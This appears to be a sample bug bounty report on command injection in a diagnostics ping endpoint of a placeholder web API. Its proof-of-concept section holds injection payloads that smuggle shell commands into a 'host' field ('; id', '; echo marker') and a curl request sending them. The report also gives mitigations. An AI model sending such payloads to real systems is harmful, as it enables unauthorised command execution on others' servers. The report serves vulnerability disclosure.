# [Critical] Command Injection in Diagnostics Endpoint Allows Arbitrary OS Command Execution

## Executive Summary
The diagnostics endpoint executes unsanitized user input in a shell context. An authenticated low-privilege user can execute arbitrary system commands on the backend host.

---

## Target Information
- Target Type: web
- Target Name: Example Program
- Program Handle: example
- Platform: hackerone
- Environment: Production
- Version/Build: 2026.05.01
- Endpoint/Component: `POST /api/v1/admin/diagnostics/ping`

---

## Severity
- Level: Critical
- CVSS: 9.8
- CWE: CWE-78
- Severity Justification: Remote command execution on production server with potential data theft and full environment compromise.

---

## Vulnerability Details
The API takes a `host` value and builds a shell command `ping -c 1 <host>` using string concatenation. Input is not validated or safely escaped. Supplying shell metacharacters leads to command injection.

---

## Preconditions
- Authenticated user account with access to diagnostics endpoint.
- Attacker can send crafted JSON payloads.

---

## Steps to Reproduce
1. Authenticate as a regular user and capture a valid bearer token.
2. Send request to diagnostics endpoint with payload:
   - `{"host":"127.0.0.1; id"}`
3. Observe command output in API response.
4. Repeat with a harmless proof marker:
   - `{"host":"127.0.0.1; echo EMMU_POC_MARKER"}`
5. Confirm marker appears in response body and server logs.

---

## Proof of Concept (PoC)

### Requests
```http
POST /api/v1/admin/diagnostics/ping HTTP/1.1
Host: api.example.com
Authorization: Bearer REDACTED
Content-Type: application/json

{"host":"127.0.0.1; id"}
```

### Responses
```http
HTTP/1.1 200 OK
Content-Type: application/json

{
  "ok": true,
  "output": "PING 127.0.0.1 ...\nuid=1001(app) gid=1001(app) groups=1001(app)"
}
```

### Exploit Code
```bash
curl -sS 'https://api.example.com/api/v1/admin/diagnostics/ping' \
  -H 'Authorization: Bearer REDACTED' \
  -H 'Content-Type: application/json' \
  --data '{"host":"127.0.0.1; echo EMMU_POC_MARKER"}'
```

---

## Evidence
- [Request/response capture](workspace/targets/TGT-123/reports/cmdiag/request_response.txt) - raw request and API response proving injection.
- [Exploit terminal screenshot](workspace/targets/TGT-123/reports/cmdiag/screenshots/terminal_cmdi_exec.png) - terminal shows exploit command and command output.
- [Application log excerpt](workspace/targets/TGT-123/reports/cmdiag/logs/app.log) - backend log confirms injected command execution.

---

## Artifacts
- `workspace/targets/TGT-123/reports/cmdiag/poc.sh`
- `workspace/targets/TGT-123/reports/cmdiag/request_response.txt`
- `workspace/targets/TGT-123/reports/cmdiag/screenshots/terminal_cmdi_exec.png`
- `workspace/targets/TGT-123/reports/cmdiag/logs/app.log`

---

## Impact
An attacker can execute arbitrary commands on the backend server. This enables data exfiltration, credential theft, persistence, and potential full compromise of connected systems.

---

## Affected Scope
- `POST /api/v1/admin/diagnostics/ping`
- Diagnostics service container
- Any host where the diagnostics worker executes shell commands

---

## Mitigation / Recommendations
- Avoid shell invocation for network checks; use safe native APIs.
- If shell is unavoidable, use strict allowlists and argument arrays, never string concatenation.
- Reject metacharacters and enforce hostname/IP validation.
- Run diagnostics component with least privileges and network segmentation.

---

## References
- https://cwe.mitre.org/data/definitions/78.html
- https://owasp.org/www-community/attacks/Command_Injection

---

## Notes
All secrets and identifiers are redacted. The PoC uses non-destructive commands only.